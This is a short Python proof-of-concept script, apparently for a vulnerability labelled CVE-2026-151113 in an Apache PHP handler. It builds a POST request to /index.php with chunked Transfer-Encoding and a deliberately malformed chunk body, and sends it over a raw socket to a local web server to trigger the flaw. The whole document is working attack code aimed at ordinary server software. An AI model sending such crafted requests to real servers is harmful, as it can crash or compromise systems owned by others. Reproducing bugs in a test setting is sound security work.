import socket

# CVE-2026-151113 apache2handler ErrorDocument reentry
body = b"invalid\r\n"
req = (
    b"POST /index.php HTTP/1.1\r\n"
    b"Host: localhost\r\n"
    b"Transfer-Encoding: chunked\r\n"
    b"\r\n" + body
)
s = socket.create_connection(("127.0.0.1", 80))
s.sendall(req)
